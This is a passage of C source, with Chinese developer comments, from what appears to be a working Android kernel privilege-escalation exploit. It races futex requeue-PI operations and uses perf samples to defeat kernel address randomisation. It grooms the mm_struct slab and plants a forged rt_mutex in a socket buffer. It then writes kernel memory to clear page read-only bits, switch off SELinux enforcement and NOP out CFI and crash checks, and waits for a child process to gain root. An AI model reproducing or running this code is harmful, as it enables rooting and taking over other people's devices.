          printf("PERF slide=%#llx hits=%d/%d CONFIDENT(minip-agree)\n",
                 (unsigned long long)c1, h1, g_nips); fflush(stdout);
          return c1;
        }
        /* ★ 不在 exploit 内 gate：两候选不一致时仍返回符号匹配结果，
           由 wrapper 用锚点（init_task.comm=="swapper"）裁决 ✓ */
        printf("PERF SLIDE-DISAGREE (match=%#llx minip=%#llx) -> use match, wrapper must verify\n",
               (unsigned long long)c1, (unsigned long long)slid); fflush(stdout);
        if (c1) return c1;
        return slid;
      }
    }
    if (h1 >= 8 && h1 >= 2*h2) {
      printf("PERF slide=%#llx hits=%d/%d CONFIDENT\n",
             (unsigned long long)c1, h1, g_nips); fflush(stdout);
      return c1;
    }
    printf("PERF SLIDE-UNRELIABLE (h1=%d h2=%d)\n", h1, h2); fflush(stdout);
    return 0;
  }
}

static void *waiter_thread(void *x){
  (void)x;
  waiter_tid=gettid();
  { char b[96]; int n = snprintf(b, sizeof b, "WORK waiter enter tid=%d\n", (int)waiter_tid); if (n > 0) snap_emit(b, (size_t)n); }
  report_self("waiter-entry");
  if (getenv("KS_SCHED_SELF")) {   /* v2.25: 照 Y7s —— victim 在 LOCK_PI 之前对 self 设 SCHED_BATCH nice=0 */
    struct sched_attr_k atv; memset(&atv, 0, sizeof atv);
    atv.size = sizeof atv; atv.sched_policy = 3; atv.sched_nice = 0;
    long rv = syscall(SYS_sched_setattr, 0, &atv, 0);
    printf("W: sched_setattr(self) ret=%ld errno=%d\n", rv, errno); fflush(stdout);
  }
  fop(f_chain,FUTEX_LOCK_PI,0,NULL,NULL,0);
  waiter_ready=1;
  while(!owner_started) usleep(1000);
  /* ★ Y7s: ROUTE_WAIT_SECONDS=2 —— waiter 的 WAIT_REQUEUE_PI 只等 2s，超时后能返回去走 requeue_complete 自旋 */
  struct timespec ts;
  /* ★ Y7s: waiter_waiting 应在真正 WAIT_REQUEUE_PI 之前才置位（原来放这里太早，main 会提前 requeue → ret=0） */
  /* ★ 阻塞前产生一批内核样本，供 perf 采样 */
  /* ★ waiter 自己打开 perf（pid=0 表示"调用线程自己"），fd 在进程内共享 */
  if (perf_setup(0) != 0)
    printf("W: perf_setup(self) failed errno=%d\n", errno);
  else
    printf("W: perf attached to self tid=%d\n", waiter_tid);
  fflush(stdout);
  { int fw = 0x1234;
    for (int k = 0; k < 3000; k++)
      syscall(SYS_futex, &fw, 0 /*FUTEX_WAIT*/, 0x9999, NULL, NULL, 0); }
  waiter_sampled = 1;      /* ★ 告诉主线程：样本已产生，可以采样了 */
  printf("W: about to block (word=%d)\n", g_word); fflush(stdout);
  waiter_waiting=1;
  while (!g_arm_go) usleep(1000);
  { const char *ws = getenv("KS_WAITSEC"); clock_gettime(CLOCK_MONOTONIC,&ts); ts.tv_sec += ws ? atoi(ws) : 5; }
  printf("W: gogot t=%lld\n", now_us()); fflush(stdout);
  { errno=0; long wr0 = fop(f_wait,FUTEX_WAIT_REQUEUE_PI,0,&ts,(void*)f_target,0);
    int we0 = errno; printf("W: WAIT_REQUEUE_PI ret=%ld errno=%d\n", wr0, we0); fflush(stdout);
    waiter_wait_ok = (wr0 == 0) ? -1 : 1; }     /* ★ Y7s */
  /* ★ Y7s：victim 自旋等 requeue_complete（sched_yield），取代我们的 done_edeadlk 等待 */
  { int rq = 0, ww = 0; while ((rq = requeue_complete) == 0 && ww < 16000) { sched_yield(); ww++; }
    printf("W: requeue_complete=%d spins=%d waiter_wait_ok=%d\n", rq, ww, waiter_wait_ok); fflush(stdout);
    if (rq == 1) done_edeadlk = 1; }
  /* ★ 绝不能在这里 printf：write() 的帧深会覆盖 W（W = X − 0x1e0） */
  while(!done_edeadlk){ for(volatile int i=0;i<20000;i++); }
  /* ★★★ 参照 Y7s main_y7s.c waiter_thread 的关键顺序：
     "detach FIRST (unlock chain so owner's LOCK_PI completes)"
     我们的 waiter 一直持有 f_chain ⇒ owner 的 LOCK_PI(f_chain) 永远不返回
     ⇒ 优先级链走不下去 ⇒ 链永不触发 ✗
     所以必须在进入 pselect 之前先 UNLOCK_PI(f_chain) ✓ */
  { int se = errno;
    long ur = fop(f_chain, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
    printf("WAITER UNLOCK chain ret=%ld errno=%d\n", ur, errno); fflush(stdout);
    errno = se; }
  /* ★ 参照 Y7s waiter_thread：UNLOCK 之后必须等 owner 真正拿到 chain
     "detach FIRST ... THEN wait for owner_chain_done" */
  /* ★ Y7s: yield 自旋等 owner_chain_done + 三项门控（requeue/等待/链完成） */
  { int w=0; while(owner_chain_done == 0 && w < 8000){ __asm__ __volatile__("yield"); w++; }
    printf("WAITER wait owner_chain_done=%d (spins %d)\n", owner_chain_done, w); fflush(stdout);
    if (done_edeadlk != 1 || owner_chain_done != 1 || waiter_wait_ok != 1) {
      printf("WAITER GATE fail: edeadlk=%d chain=%d wait_ok=%d — PARK (不退出，保住内核栈/窗口)\n", done_edeadlk, owner_chain_done, waiter_wait_ok); fflush(stdout);
      /* ★ 不 _exit：线程退出会释放它的内核栈（= 窗口 W）→ 假结构消失 → misc_open 崩 */
      for (;;) __asm__ __volatile__("yield"); } }
  if (getenv("KS_WSTAMP")) {   /* ★ v2.0: waiter 窗口线程自己做 stamp（探路：测 setsockopt 拷贝落点） */
    printf("WSTAMP about-socket\n"); fflush(stdout);
    int s2 = socket(stamp_af(), SOCK_DGRAM, 0);
    printf("WSTAMP sock-created s2=%d errno=%d\n", s2, errno); fflush(stdout);   /* v2.51: KS_IP4STAMP -> AF_INET */
    unsigned char b2[264]; memset(b2, 0, sizeof b2);
    { uint64_t C = gw_c();   /* v2.43: 与 KS_COFF/gw_c 统一 */
      build_bridge_image(b2, C, pst_tgt(), 4);
      if (getenv("KS_WPROBE")) {   /* ★ v2.4: waiter 自己 perf 采样 setsockopt 的 do_ipv6 SP（落点 = SP+0x30，不依赖桥） */
        int wtid = (int)syscall(SYS_gettid);
        errno = 0;
        int ps = perf_setup(wtid);
        printf("WPROBE perf_setup=%d errno=%d tid=%d\n", ps, errno, wtid); fflush(stdout);
      }
      errno = 0;
      int rr2 = getenv("KS_DEEPSOCK") ? deep_setsockopt(s2, b2, 264) : setsockopt(s2, stamp_lvl(), MCAST_JOIN_SOURCE_GROUP, b2, 264);  /* v2.44/v2.51 */
      if (getenv("KS_WPROBE")) { for (int wq=0; wq<200; wq++) setsockopt(s2, stamp_lvl(), MCAST_JOIN_SOURCE_GROUP, b2, 264); }   /* v2.6 */
      printf("WSTAMP setsockopt=%d errno=%d (C=%#llx, g_W=%#llx off=%#llx)\n", rr2, errno, (unsigned long long)C, (unsigned long long)g_W, (unsigned long long)(g_W-C)); fflush(stdout);
      if (getenv("KS_WPROBE")) { int wtid = (int)syscall(SYS_gettid);
        uint64_t fsp = perf_sp_iprange(wtid, 0xffffff8008089240ULL + g_sel_slide, 0xffffff8008089800ULL + g_sel_slide);
        printf("WPROBE doipv6_sp=%#llx win=%#llx (expect win=SP+0x30)\n", (unsigned long long)fsp, (unsigned long long)(fsp+0x30)); fflush(stdout);
        perf_close(); }
      if (getenv("KS_WPROBE2")) {   /* v2.48: measure connect(sockaddr) copy_from_user SP */
        struct sockaddr_in6 sa6; memset(&sa6, 0, sizeof sa6);
        sa6.sin6_family = AF_INET6; sa6.sin6_port = htons(12345);
        sa6.sin6_addr.s6_addr[15] = 1;   /* ::1 */
        int wtid2 = (int)syscall(SYS_gettid);
        errno = 0; int ps2 = perf_setup(wtid2);
        int wr = connect(s2, (struct sockaddr *)&sa6, sizeof sa6);
        int we = errno;
        for (int wc2 = 0; wc2 < 200; wc2++) connect(s2, (struct sockaddr *)&sa6, sizeof sa6);   /* v2.49: more samples */
        uint64_t fsp2 = perf_sp_iprange(wtid2, 0xffffff8008089240ULL + g_sel_slide, 0xffffff8008089800ULL + g_sel_slide);
        uint64_t fsp2_all = perf_sp_iprange(wtid2, 0, 0);   /* v2.50: no IP filter */
        printf("WPROBE2 connect wr=%d errno=%d perf=%d sp=%#llx win=%#llx all=%#llx\n", wr, we, ps2, (unsigned long long)fsp2, (unsigned long long)(fsp2+0x30), (unsigned long long)fsp2_all); fflush(stdout);
        perf_close(); } }
    close(s2);
  }
  for (g_stage = 0; g_stage < 1; g_stage++) {   /* ★ 只做 stage 0：stage1 的第二次 stamp 会崩（install 后并发） */
    pselect_forge();          /* 阻塞：main 往管道写 1 字节后返回 */
    forged = g_stage + 1;
    { int w=0; while (armed && w < 3000000) { waiter_stamp_once(); if (getenv("KS_NOSLEEP")) __asm__ __volatile__("yield"); else usleep(1000); w++; } }  /* v2.56: 等待循环里也响应 cmd5 */
  }
  /* ★ v2.7: waiter 自己承担 br_stamp 的 stamp（同窗 C=g_W-0xF0），取代 CS 线程 */
  if (getenv("KS_WSTAMP")) {
    int s3 = socket(stamp_af(), SOCK_DGRAM, 0);   /* v2.51 */
    for (;;) {
      if (g_cs_cmd == 5) {
        if (getenv("KS_SKIPCMD5")) { g_br_rc = 0; g_cs_stamp_rc = 0; g_cs_stamp_errno = 0; g_cs_t6 = now_us(); g_cs_cmd = 6; continue; }   /* v2.53 */
        if (getenv("KS_YIELD")) sched_yield();   /* v2.59 */
        unsigned char b3[264]; memset(b3, 0, sizeof b3);
        build_bridge_image(b3, gw_c(), g_br_target, g_br_size);
        errno = 0;
        int r3 = setsockopt(s3, stamp_lvl(), MCAST_JOIN_SOURCE_GROUP, b3, 264);   /* v2.51 */
        g_br_rc = r3; g_cs_stamp_rc = r3; g_cs_stamp_errno = errno; g_cs_t6 = now_us(); g_cs_cmd = 6;
        continue;
      }
      if (!g_br_hammer) { g_br_paused = 1; while (!g_br_hammer && g_cs_cmd != 5) __asm__ __volatile__("yield"); g_br_paused = 0; continue; }
      __asm__ __volatile__("yield");
    }
  }
  /* ★ 原为 while(1){ for(volatile int i=0;i<20000;i++); } —— 裸空转 100%CPU
     42 个 parked gl ⇒ load 65 ⇒ arming 失败。改成 sleep 循环。 */
  while(1) { if (getenv("KS_NOSLEEP")) __asm__ __volatile__("yield"); else usleep(1000); }   /* v2.54 */
  return NULL;
}
static void *owner_thread(void *x){
  (void)x;
  owner_tid=gettid();
  report_self("owner-entry");
  fop(f_target,FUTEX_LOCK_PI,0,NULL,NULL,0);
  while(!waiter_ready) usleep(1000);
  owner_started=1;
  owner_armed=1;     /* ★ Y7s: owner_armed (after waiter_ready) */
  { int se = errno;
    long cr = fop(f_chain,FUTEX_LOCK_PI,0,NULL,NULL,0);
    int ce = errno;
    /* ★ 参照 Y7s owner_thread：LOCK_PI(f_chain) 返回后报告 owner_chain_done */
    owner_chain_done = (cr == 0) ? 1 : -1;
    printf("OWNER chain done ret=%ld errno=%d chain_done=%d\n", cr, ce, owner_chain_done); fflush(stdout);
    errno = se; }
  return NULL;
}
unsigned long long ks_scan_lo = 0xffffffc000000000ULL;

static long meminfo_kb(const char *key) {
  FILE *f = fopen("/proc/meminfo", "r");
  if (!f) return -1;
  char line[256]; long v = -1; size_t kl = strlen(key);
  while (fgets(line, sizeof line, f)) {
    if (strncmp(line, key, kl) == 0 && line[kl] == ':') { sscanf(line + kl + 1, "%ld", &v); break; }
  }
  fclose(f);
  return v;
}
static long memfree_kb(void) {
  FILE *f = fopen("/proc/meminfo", "r");
  if (!f) return -1;
  char line[256]; long v = -1;
  while (fgets(line, sizeof line, f)) {
    if (strncmp(line, "MemFree:", 8) == 0) { sscanf(line + 8, "%ld", &v); break; }
  }
  fclose(f);
  return v;
}

static int g_order = 3;
unsigned long long ks_scan_hi = 0xffffffc400000000ULL;
static uint64_t g_win_lo = 0xffffffdc80000000ULL;
static uint64_t g_win_hi = 0xffffffdf7ffff000ULL;

static char g_self[256];
static void dump_caps_file(const char *path) {
  FILE *fs = fopen("/proc/self/status", "r"), *fo = fopen(path, "w");
  if (fo) {
    if (fs) { char ln[256]; while (fgets(ln, sizeof ln, fs)) {
      if (!strncmp(ln,"Uid:",4)||!strncmp(ln,"Cap",3)||!strncmp(ln,"NoNewPrivs",10)||!strncmp(ln,"Seccomp",7)) fputs(ln, fo); } }
    fprintf(fo, "securebits=0x%lx\n", (unsigned long)prctl(27, 0, 0, 0, 0));
    fclose(fo);
  }
  if (fs) fclose(fs);
}

static volatile int g_g1stamp_dummy;
extern void ks_tramp(void (*fn)(void));
static void g1stamp_cb(void) { g_g1stamp_dummy = br_stamp(0, pst_tgt(), 4); }
static void do_perm_block(void) {
          if (getenv("KS_EARLYBR") && g_br_fd >= 0) {   /* ★ perm 前再 heal 一次（窗口压到微秒） */
            if (br_stamp(0, pst_tgt(), 4) == 0) { printf("PERM-HEAL ok\n"); fflush(stdout); }
            }
                    uint64_t g1 = 0;
          { int _r; for (_r=0; _r<4; _r++) {
              if (getenv("KS_TEXTREAD")) { if (br_kread(0xffffff8009d018b0ULL + g_sel_slide, &g1, 8) == 8 && g1) break; }
              else { if (br_bid_k(0xffffff8009d018b0ULL + g_sel_slide, 4, &g1) >= 0 && g1) break; }
            } if (!g1) printf("perm g1 read fail after 4 tries\n"); }
          uint64_t va = 0xffffff8009d02af8ULL + g_sel_slide;
          uint64_t pte_i = 0, pte_l = 0;
          uint64_t pa_i = pgwalk_pte(va, g1, &pte_i);
          printf("FINM perm va=%#llx pa_i=%#llx pte_i=%#llx g1=%#llx\n", (unsigned long long)va, (unsigned long long)pa_i, (unsigned long long)pte_i, (unsigned long long)g1); fflush(stdout);
          if (pa_i && pte_i) {
            uint64_t ph = pte_i & 0x0000FFFFFFFFF000ULL;
            uint64_t linva = ph + 0xffffffc000000000ULL - g1;
            uint64_t pa_l = pgwalk_pte(linva, g1, &pte_l);
            printf("FINM perm linva=%#llx pa_l=%#llx pte_l=%#llx\n", (unsigned long long)linva, (unsigned long long)pa_l, (unsigned long long)pte_l); fflush(stdout);
            if (pa_l && pte_l) {
              uint64_t n1 = pte_i & ~(1ULL << 7), n2 = pte_l & ~(1ULL << 7);
              int w1 = br_kwrite(pa_i, &n1, 8), w2 = br_kwrite(pa_l, &n2, 8);
              printf("FINM perm pte un-ro w1=%d w2=%d\n", w1, w2); fflush(stdout);
              uint8_t z = 0;
              /* 只写 enforcing 字节（+1），保留 initialized=1：写 4 字节会把 initialized 清 0，
                 导致 SELinux 变"未 load_policy"：SID->context EINVAL、binder 安全校验 EINVAL，
                 system_server 崩 → 整个 UI 崩（R6 boot 已观测，见 §103.985）。 */
              int w3 = getenv("KS_NOENFW") ? 0 : br_kwrite(linva + (va & 0xFFF) + 1, &z, 1);
              printf("FINM perm write enforcing(byte+1)=0 via lin -> %d\n", w3); fflush(stdout);
              { uint64_t sb = 0; int sr = br_kread(linva + (va & 0xFFF), &sb, 8);
                printf("FINM perm state bytes=%#llx r=%d (init byte3=%d)\n", (unsigned long long)sb, sr, (int)((sb >> 24) & 0xff)); fflush(stdout); }
              { int ef = open("/sys/fs/selinux/enforce", O_RDONLY); char b[8] = {0};
                if (ef >= 0) { ssize_t r = read(ef, b, 7); (void)r; close(ef); }
                printf("FINM perm enforce now='%s'\n", b); fflush(stdout); }
              if (getenv("KS_CFIPATCH")) {
                uint64_t pva = 0xffffff80081f8888ULL + g_sel_slide;
                uint64_t pte_c = 0, pte_c2 = 0;
                uint64_t pa_c = pgwalk_pte(pva, g1, &pte_c);
                if (pa_c && pte_c) {
                  uint64_t phc = pte_c & 0x0000FFFFFFFFF000ULL;
                  uint64_t linc = phc + 0xffffffc000000000ULL - g1;
                  uint64_t pa_c2 = pgwalk_pte(linc, g1, &pte_c2);
                  printf("FINM cfipatch pva=%#llx pa=%#llx pte=%#llx linc=%#llx pa2=%#llx pte2=%#llx\n", (unsigned long long)pva, (unsigned long long)pa_c, (unsigned long long)pte_c, (unsigned long long)linc, (unsigned long long)pa_c2, (unsigned long long)pte_c2); fflush(stdout);
                  if (pa_c2 && pte_c2) {
                    uint64_t nn1 = pte_c & ~(1ULL << 7), nn2 = pte_c2 & ~(1ULL << 7);
                    int q1 = br_kwrite(pa_c, &nn1, 8), q2 = br_kwrite(pa_c2, &nn2, 8);
                    printf("FINM cfipatch pte wr q1=%d q2=%d\n", q1, q2); fflush(stdout);
                    uint32_t nop = 0xd503201f;
                    int wp = br_kwrite(linc + (pva & 0xFFF), &nop, 4);
                    printf("FINM cfipatch wrote nop -> %d\n", wp); fflush(stdout);
                  }
                }
              }

              if (getenv("KS_PATCHDIE")) {
                uint64_t pva2 = 0xffffff8008202becULL + g_sel_slide;
                uint64_t pte_d = 0, pte_d2 = 0;
                uint64_t pa_d = pgwalk_pte(pva2, g1, &pte_d);
                if (pa_d && pte_d) {
                  uint64_t phd = pte_d & 0x0000FFFFFFFFF000ULL;
                  uint64_t lind = phd + 0xffffffc000000000ULL - g1;
                  uint64_t pa_d2 = pgwalk_pte(lind, g1, &pte_d2);
                  printf("FINM patchdie pva=%#llx pa=%#llx pte=%#llx lind=%#llx pa2=%#llx pte2=%#llx\n", (unsigned long long)pva2, (unsigned long long)pa_d, (unsigned long long)pte_d, (unsigned long long)lind, (unsigned long long)pa_d2, (unsigned long long)pte_d2); fflush(stdout);
                  if (pa_d2 && pte_d2) {
                    uint64_t d1 = pte_d & ~(1ULL << 7), d2 = pte_d2 & ~(1ULL << 7);
                    int x1 = br_kwrite(pa_d, &d1, 8), x2 = br_kwrite(pa_d2, &d2, 8);
                    printf("FINM patchdie pte wr x1=%d x2=%d\n", x1, x2); fflush(stdout);
                    uint32_t nopd = 0xd503201f;
                    int wd = br_kwrite(lind + (pva2 & 0xFFF), &nopd, 4);
                    printf("FINM patchdie wrote nop -> %d\n", wd); fflush(stdout);
                  }
                }
              }
              g_perm_ok = 1;
              printf("FINM perm ok, continuing\n"); fflush(stdout);
            }
          }
        }
static volatile int g_trap_arm = 0;
static void *trap_poll_thread(void *x) {
  (void)x;
  uint64_t sc = (uint64_t)g_uhid_slot + 0x10;
  uint64_t init = 0;
  for (int i = 0; i < 2000; i++) { if (br_kread(sc, &init, 8) == 8) break; usleep(1000); }
  for (int i = 0; i < 60000; i++) {
    if (!g_trap_arm) { usleep(3000); continue; }
    uint64_t v0 = 0;
    if (br_kread(sc, &v0, 8) == 8 && v0 != init) {
      printf("TRAPFAIL addr=%#llx init=%#llx\n", (unsigned long long)v0, (unsigned long long)init);
      fflush(stdout);
      break;
    }
    usleep(1000);
  }
  return NULL;
}
int main(int argc, char **argv){
  g_argv_g = argv;
  snprintf(g_self, sizeof g_self, "%s", argv[0]);
  if (argc > 2 && !strcmp(argv[1], "dumpcaps")) { dump_caps_file(argv[2]); return 0; }
  { const char *lp = getenv("KS_LOG"); if (!lp) lp = "/data/local/tmp/sel.log";
    int lf = open(lp, O_WRONLY|O_CREAT|O_TRUNC|(getenv("KS_LOGSYNC") ? O_SYNC : 0), 0644);   /* v5.01: 默认不用 O_SYNC（避免每次 printf 同步落盘扰动时序）；需要耐久时设 KS_LOGSYNC=1 */
    if (lf >= 0) { dup2(lf, 1); dup2(lf, 2); close(lf); } }
  { int cf = open("/data/local/tmp/child_alive", O_WRONLY|O_CREAT|O_TRUNC, 0666); if (cf >= 0) { int _hi = fcntl(cf, F_DUPFD, 610); if (_hi >= 0) { close(cf); cf = _hi; } g_child_fd = cf; } }
  setvbuf(stdout, NULL, _IONBF, 0);
  snap_open();
  install_sigs();
  if (getenv("KS_PREFORK")) { pid_t _c = fork(); if (_c == 0) { syscall(SYS_prctl, 15, "ghchild", 0, 0, 0); for (int _i = 0; _i < 200000; _i++) { if (getuid() == 0) break; usleep(5000); } setsid(); { int _fd = open("/data/local/tmp/ghchild_alive", O_WRONLY|O_CREAT|O_TRUNC, 0666); if (_fd >= 0) { char _b[80]; int _n = snprintf(_b, sizeof _b, "pid=%d uid=%d euid=%d\n", (int)getpid(), (int)getuid(), (int)geteuid()); ssize_t _w = write(_fd, _b, (size_t)_n); (void)_w; fsync(_fd); close(_fd); } } for (;;) pause(); } else { printf("PREFORK child=%d\n", (int)_c); fflush(stdout); } }
  if (getenv("KS_EARLYMEM")) { g_memfd_early = open("/proc/self/mem", O_RDWR);
    if (g_memfd_early >= 0) { int _hi = fcntl(g_memfd_early, F_DUPFD, 600); if (_hi >= 0) { close(g_memfd_early); g_memfd_early = _hi; } }
    if (getenv("KS_LOG")) { printf("EARLYMEM fd=%d errno=%d\n", g_memfd_early, errno); fflush(stdout); } }

  if (argc >= 3) { g_win_lo = strtoull(argv[1],0,0); g_win_hi = strtoull(argv[2],0,0); }
  { const char *a=getenv("KS_SCAN_LO"), *b=getenv("KS_SCAN_HI");
    if (a) ks_scan_lo=strtoull(a,0,0); if (b) ks_scan_hi=strtoull(b,0,0); }
  { const char *o=getenv("KS_ORDER"); if (o) g_order=atoi(o);
    const char *bs=getenv("KS_BITSHIFT"); if (bs) g_bitshift=atoi(bs); }
  printf("WIN: 0x%llx - 0x%llx\n",(unsigned long long)g_win_lo,(unsigned long long)g_win_hi); fflush(stdout);
  setvbuf(stdout,NULL,_IONBF,0);
  if (argc > 1) g_lo = atoi(argv[1]);
  if (argc > 2) g_hi = atoi(argv[2]);
  if (argc > 2) g_delay_us  = atoi(argv[2]);
  printf("VER:SW2 word=%d\n", g_word); fflush(stdout);
  socketpair(AF_UNIX,SOCK_DGRAM,0,sv);
  if (pipe(g_pipe) != 0) { perror("pipe"); return 1; }
  /* ★ 把 g_pipe 搬到高位 fd，避免 scratch 线程的 dup2（fd 3..319）覆盖它 */
  { int r0 = fcntl(g_pipe[0], F_DUPFD, 400);
    int w0 = fcntl(g_pipe[1], F_DUPFD, 400);
    if (r0 >= 0 && w0 >= 0) { close(g_pipe[0]); close(g_pipe[1]);
      g_pipe[0] = r0; g_pipe[1] = w0;
      printf("PIPE moved to %d,%d\n", g_pipe[0], g_pipe[1]); fflush(stdout); } }
  /* ★ 页塑造：fork N 个子进程并用 /proc/<pid>/mem 钉住它们的 mm（mmgrab） */
  {
    int nfork = 0, pinned = 0;
    for (int i = 0; i < nfork; i++) {
      pid_t c = fork();
      if (c == 0) { for (;;) pause(); }        /* 子进程常驻 */
      if (c < 0) break;
      char path[64]; snprintf(path, sizeof path, "/proc/%d/mem", (int)c);
      int fd = open(path, O_RDONLY);
      if (fd >= 0) pinned++;
    }
    printf("VER:GROOM forked=%d pinned=%d\n", nfork, pinned); fflush(stdout);
  }
  if (!getenv("KS_LEAK")) {
    printf("SKIP-LEAK (no KS_LEAK)\n"); fflush(stdout);
    goto have_page;
  }
  /* ★ 让 bruteforce 扫描窗口 = 我们的窗口 */
  ks_scan_lo = (unsigned long long)g_win_lo;
  ks_scan_hi = (unsigned long long)g_win_hi;
  printf("LEAK enabled, scan %#llx-%#llx\n", ks_scan_lo, ks_scan_hi); fflush(stdout);
  /* ===== 按参考的顺序：子进程做碰撞检测 → 父进程 bruteforce → close 释放 → skb 回收 ===== */
  size_t mm = (size_t)-1;
  {
    /* ★ 按参考：先创建大量子进程填满 mm_struct slab，再成批释放 */
    enum { NOBJ = 0x8000 / MMSZ, NFILL = NOBJ * 32 };
    static pid_t fill_pid[NFILL];
    static int fill_fd[NFILL];
    int nfill = 0;
    for (int i = 0; i < NFILL/2; i++) {
      pid_t c = fork();
      if (c == 0) { for (;;) pause(); }
      if (c < 0) break;
      char pp[64]; snprintf(pp, sizeof pp, "/proc/%d/mem", (int)c);
      int fd = open(pp, O_RDONLY);
      if (fd < 0) { kill(c, SIGKILL); break; }
      fill_pid[nfill] = c; fill_fd[nfill] = fd; nfill++;
    }
    printf("FILL(pre) n=%d objs=%d MemFree=%ld\n", nfill, NOBJ, memfree_kb()); fflush(stdout);

    struct kernelsnitch_shared_state *ks =
        kernelsnitch_setup(MMSZ, (size_t)g_order, (size_t)(sysconf(_SC_NPROCESSORS_ONLN)), 4, 1, 0);   /* verbose=1 便于观察 */
    pid_t lc = fork();
    if (lc == 0) { kernelsnitch_find_collisions(ks); _exit(0); }
    char pmpath[64]; snprintf(pmpath, sizeof pmpath, "/proc/%d/mem", (int)lc);
    int memfd_leak = open(pmpath, O_RDONLY);
    int st; waitpid(lc, &st, 0);
    printf("LEAKCHILD pid=%d memfd=%d\\n", (int)lc, memfd_leak); fflush(stdout);
    /* 先填一半后再 fork 泄漏子进程，这里补另一半 */
    for (int i = 0; i < NFILL/2 && nfill < NFILL; i++) {
      pid_t c2 = fork();
      if (c2 == 0) { for (;;) pause(); }
      if (c2 < 0) break;
      char pp2[64]; snprintf(pp2, sizeof pp2, "/proc/%d/mem", (int)c2);
      int fd2 = open(pp2, O_RDONLY);
      if (fd2 < 0) { kill(c2, SIGKILL); break; }
      fill_pid[nfill] = c2; fill_fd[nfill] = fd2; nfill++;
    }
    printf("FILL(total)=%d MemFree=%ld Slab=%ld\n", nfill, memfree_kb(), meminfo_kb("Slab")); fflush(stdout);

    if (kernelsnitch_found_collisions(ks)) {
      /* 参考做的大小重试 */
      static const size_t try_sz[] = { 0x380, 0x378, 0x388, 0x370, 0x390,
                                       0x398, 0x3a0, 0x3a8, 0x3b0, 0x3b8,
                                       0x3c0, 0x3c8, 0x3d0, 0x3e0, 0x3f0, 0x400 };
      for (size_t si = 0; si < sizeof(try_sz)/sizeof(try_sz[0]) && mm == (size_t)-1; si++) {
        ks->mm_struct = (size_t)-1;
        ks->found = 0;
        ks->mm_struct_sz = try_sz[si];
        kernelsnitch_bruteforce(ks);
        size_t cand = ks->mm_struct;
        printf("KS sz=0x%zx mm=0x%zx", try_sz[si], cand);
        int aligned = (cand != (size_t)-1) && ((cand & (((uint64_t)1 << (12 + g_order)) - 1)) % try_sz[si]) == 0;
        int inmap   = (cand != (size_t)-1) && (cand >= g_win_lo) && (cand < g_win_hi);
        if (aligned && inmap) { mm = cand; printf("  ACCEPT\n"); }
        else printf("  reject (al=%d in=%d)\n", aligned, inmap);
        fflush(stdout);
      }
    } else {
      printf("collisions failed\\n"); fflush(stdout);
    }
    kernelsnitch_cleanup(ks);

    if (mm != (size_t)-1) {
      g_use_mm = 1;
      /* ★ 用泄漏到的 mm 作为读目标：mm->owner (offset 0x328) */
      { const char *ro = getenv("KS_MMOFF");
        /* ★ 修正：mm->owner = 0x328（mm_update_next_owner: ldr x8,[x0,#808]）
           原来写成 0x320 是错的，读到的不是 owner ✗ */
        g_read_target = (uint64_t)mm + (ro ? strtoull(ro,0,0) : 0x328); }
      printf("MMREAD target = mm+0x328 = %#llx (mm=%#llx)\n",
             (unsigned long long)g_read_target, (unsigned long long)mm); fflush(stdout);
      base = ((uint64_t)mm) & ~(((uint64_t)1 << (12 + g_order)) - 1);
      /* ---- 构造 skb payload ---- */
      static char skb[0x8000];
      memset(skb, 0x41, sizeof skb);
      uint64_t pl = base;                     /* payload_base = 页起始（delta=0） */
      { const char *ma = getenv("KS_MMADD");
        if (ma) { fake_lock = (uint64_t)mm + (uint64_t)strtoull(ma,0,0);
                  fake_w0   = fake_lock; }
        else    { fake_lock = pl + LOCK_OFF; fake_w0 = fake_lock; } }
      /* fake_w0 已在上面设为 fake_lock（自指）*/
      *(uint64_t*)(skb + LOCK_OFF + 0x00) = 0;              /* wait_lock */
      *(uint64_t*)(skb + LOCK_OFF + 0x08) = fake_lock;      /* rb_root */
      *(uint64_t*)(skb + LOCK_OFF + 0x10) = fake_lock;      /* rb_leftmost → 自指 */
      *(uint64_t*)(skb + LOCK_OFF + 0x18) = 0;              /* owner */
      /* ★ 自指结构：fake_w0 == fake_lock，一个 0x48 字节区域同时充当 lock 和 waiter
       *   +0x00 = 0          wait_lock（trylock）
       *   +0x08 = fake_lock  rb_root
       *   +0x10 = fake_lock  rb_leftmost  → 指向自己
       *   +0x18 = 0          owner
       *   +0x38 = fake_lock  waiter->lock == lock  ← 条件 3 自动成立
       *   +0x40 = 1000       prio
       */
      *(uint64_t*)(skb + LOCK_OFF + 0x38) = fake_lock;
      *(uint64_t*)(skb + LOCK_OFF + 0x40) = 1000;

      /* ---- 成批释放所有填充对象 ---- */
      {   /* 统计 kill+wait 之前仍存活的子进程数 */
          int alive = 0;
          for (int i = 0; i < nfill; i++) {
            char pb[64]; snprintf(pb, sizeof pb, "/proc/%d/stat", (int)fill_pid[i]);
            if (access(pb, F_OK) == 0) alive++;
          }
          printf("ALIVE_BEFORE=%d/%d\n", alive, nfill); fflush(stdout);
      }
      int kill_ok = 0, wait_ok = 0;
      for (int i = 0; i < nfill; i++) {
        close(fill_fd[i]);
        if (kill(fill_pid[i], SIGKILL) == 0) kill_ok++;
      }
      for (int i = 0; i < nfill; i++) {
        int st; if (waitpid(fill_pid[i], &st, 0) == fill_pid[i]) wait_ok++;
      }
      {   int alive = 0;
          for (int i = 0; i < nfill; i++) {
            char pb[64]; snprintf(pb, sizeof pb, "/proc/%d/stat", (int)fill_pid[i]);
            if (access(pb, F_OK) == 0) alive++;
          }
          printf("ALIVE_AFTER=%d/%d kill_ok=%d wait_ok=%d\n", alive, nfill, kill_ok, wait_ok);
          fflush(stdout);
      }
      printf("RELEASED fill=%d MemFree=%ld Slab=%ld\n", nfill, memfree_kb(), meminfo_kb("Slab")); fflush(stdout);

      /* ---- ★ 绑核：SLUB per-CPU 缓存与 buddy PCP 都是按 CPU 分的，
       *      释放与申请必须在同一个 CPU 上 ---- */
      { cpu_set_t cs; CPU_ZERO(&cs); CPU_SET(0, &cs);
        sched_setaffinity(0, sizeof cs, &cs); }
      printf("PINNED cpu0 MemFree=%ld\n", memfree_kb()); fflush(stdout);

      /* ---- pcp shaping ---- */
      int pcp[2]; socketpair(AF_UNIX, SOCK_STREAM, 0, pcp);
      send(pcp[0], skb, sizeof skb, 0);
      for (int i=0;i<4;i++) sched_yield();

      /* ---- 释放被泄漏的 mm ---- */
      /* ★★★ 先把所有 socket 建好（这一步很慢），再 close(memfd_leak)，
       *       让"释放 → 分配"的窗口压到最小 */
      enum { NSOCK = 32, NSEND = 16 };
